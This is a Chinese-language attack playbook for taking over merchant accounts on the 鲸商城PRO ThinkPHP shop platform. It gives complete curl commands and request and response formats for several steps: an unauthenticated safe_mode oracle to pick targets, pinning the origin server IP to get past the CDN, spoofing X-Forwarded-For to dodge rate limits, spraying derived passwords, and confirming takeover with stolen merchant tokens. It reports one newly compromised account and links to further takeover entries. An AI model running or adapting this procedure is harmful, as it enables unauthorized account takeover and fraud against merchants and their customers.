# 鲸商城PRO 商户账号池 safe_mode 分桶 → 派生口令有界喷洒

产品：鲸商城PRO（TThinkPHP8 商城）。
两个关键端点：
- 分桶（免鉴权）：`POST /index.php/adminApi/auth/checkSafeMode`
- 登录：`POST /index.php/merchantApi/user/login`
- 验证：`POST /index.php/merchantApi/user/userinfo`

> 凭据与个人信息已脱敏：`<MERCHANT_USER>` / `<DERIVED_PWD>` / `<MERCHANT_TOKEN>` /
> `<MOBILE>` / `<NICKNAME>` / `<CONTACT>` / `<ORIGIN_IP>` / `<ORIGIN_VHOST>`。
> 关联条目：kb 801（命中之后如何用 merchant_token 完整接管）、kb 822（safe_mode=1 的三态 oracle）、
> kb 928（checkSafeMode 免鉴权 oracle）、kb 600（XFF 解限流）、kb 611（用户名枚举）。

## 1. 核心判据：safe_mode=0 的账号，登录没有 safecode 层

鲸商城PRO 的商户登录对 `safe_mode=1` 的账号要求额外的 `safecode`（二级密码），
响应出现第三种形态（约 70B「二级密码不正确」），此时口令命中不等于可登录。

而 `safe_mode=0` 的账号**完全不校验 safecode**，登录响应退化为纯二值：

| 形态 | 体积（本部署） | 含义 |
|---|---|---|
| 成功 | 200 / ~114B | `{"code":1,"msg":"登录成功","data":{"merchant_token":"<UUID>"}}` |
| 失败 | 200 / ~76B | `{"code":0,"msg":"用户名或密码不正确","data":null}` |
| 限流 | 200 / ~92B / 104B | 「操作频繁请10分钟后重试」/「错误次数太多」 |

体积随部署/语言包变化，**只用 code + msg + token 非空作判据**，体积只做同部署内分流。

`safe_mode` 本身可以零凭据读出（见 kb 928）：

```
POST /index.php/adminApi/auth/checkSafeMode HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"username":"<候选商户名>"}
```
```json
{"code":1,"msg":"success","data":{"safe_mode":0}}
```

于是攻击顺序从「广撒网 + 三态判定」改为：
**先分桶 → 只打 safe_mode=0 → 每账号 2–3 发派生口令**。

## 2. 通信前置（否则全是假响应）

```bash
curl -s --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> \
  -H 'Host: <HOST>' \
  -H 'X-Forwarded-Host: <ORIGIN_VHOST>' \
  -H 'X-Forwarded-For: <RANDOM_PUBLIC_IP>' \
  -H 'Content-Type: application/json' \
  -d '{"username":"<MERCHANT_USER>"}' \
  https://<HOST>/index.php/adminApi/auth/checkSafeMode
```

- 目标在 CDN 后：必须 `--noproxy '*'` + `--resolve` 钉源站 IP，否则拿到的是挑战页/代理页的假 200。
- 源站按 vhost 路由时补 `X-Forwarded-Host: <ORIGIN_VHOST>`。
- 逐发随机 `X-Forwarded-For`（部分部署还认 `True-Client-IP`），否则第 7 发起进限流桶。
- 节奏 **≥3.9s/发**，单并发；不要并发抢同一账号（可能顶号）。

## 3. 分桶

对已枚举的商户名清单（枚举方法见 kb 611）逐条跑 checkSafeMode，记录：

- `safe_mode=0` → 进喷洒桶（本例 42 个）
- `safe_mode=1` → 先跳过（命中口令也只到 70B 三态，要另备 safecode；见 kb 822）

## 4. 有界派生口令矩阵

每账号 2–3 发，优先级：

1. **用户名派生**（最高先验）：账号名整串、尾段数字变换。本例命中项即尾段 `123 → 321`
   （`<MERCHANT_USER>` 的尾号反转/替换）。
2. 用户名 + 固定 3 位数字后缀。
3. 通用池：`123456` / `888888` / `666666`。

预算摊到账号数上而不是单账号深挖：本例 **42 账号 / 105 发 = 2.5 发/账号**。

```bash
# 单发（命中即记 token，停止对该账号继续）
curl -s --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> \
  -X POST 'https://<HOST>/index.php/merchantApi/user/login' \
  -H 'Host: <HOST>' -H 'X-Forwarded-Host: <ORIGIN_VHOST>' \
  -H 'X-Forwarded-For: <RANDOM_PUBLIC_IP>' \
  -H 'Content-Type: application/json' \
  -d '{"username":"<MERCHANT_USER>","password":"<DERIVED_PWD>"}'
```

判定：

- `code=1` + `msg=登录成功` + `data.merchant_token` 非空 → **命中**，进入第 5 步。
- `code=0` + `用户名或密码不正确` → 换下一发。
- 限流文案 → 换头/放缓（kb 600）。
- 本桶出现 `二级密码不正确` → 分桶判断有误（或账号 safe_mode 被改），按 safe_mode=1 处理。

## 5. 接管验证

```
POST /index.php/merchantApi/user/userinfo HTTP/1.1
Host: <HOST>
Merchant-Token: <MERCHANT_TOKEN>
Content-Type: application/json

{}
```
```json
{"code":1,"msg":"success","data":{
  "id":1110,"mobile":"<MOBILE>","username":"<MERCHANT_USER>",
  "nickname":"<NICKNAME>","contact_qq":"<CONTACT>"}}
```

判据：`code=1` 且 `data.id` **不在既有已控 uid 集合内**（本例既有集合 {73,84,1091}，
本次为 uid=1110），即证明是新接管账号而不是重复计数。
拿到 `data.token`（店铺 token）后可走 kb 751 的买家端面；资金/订单面见 kb 801。

## 6. 数量与边界

- 本例 42 个 safe_mode=0 账号、105 发，命中 1 个（约 1/42 账号），其余 104 发全 76B。
- 这是 **单账号命中率**，不是全站通用口令；换池子必须先做阳性对照。
- 影响面仍是单商户接管：`/merchantApi` 订单接口按 token 自作用域，
  不构成跨商户横向（详见 kb 801 §3.4）。

## 7. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| checkSafeMode 返回异常/假 200 | 走了代理或 CDN；`--noproxy '*'` + `--resolve` 钉源站，必要时补 `X-Forwarded-Host` |
| checkSafeMode「用户名不存在」 | 账号不存在，先回 kb 611 用 forget oracle 复核清单 |
| 全 76B | 字典不对；先用已知可用账号做阳性对照确认链路 |
| 92B/104B 限流 | XFF 未逐发随机或速率 >1/3.9s |
| 出现 70B「二级密码不正确」 | 该账号实为 safe_mode=1，退出本桶 |
| token 拿不到 userinfo | 会话表按域名隔离，回签发域名验证 |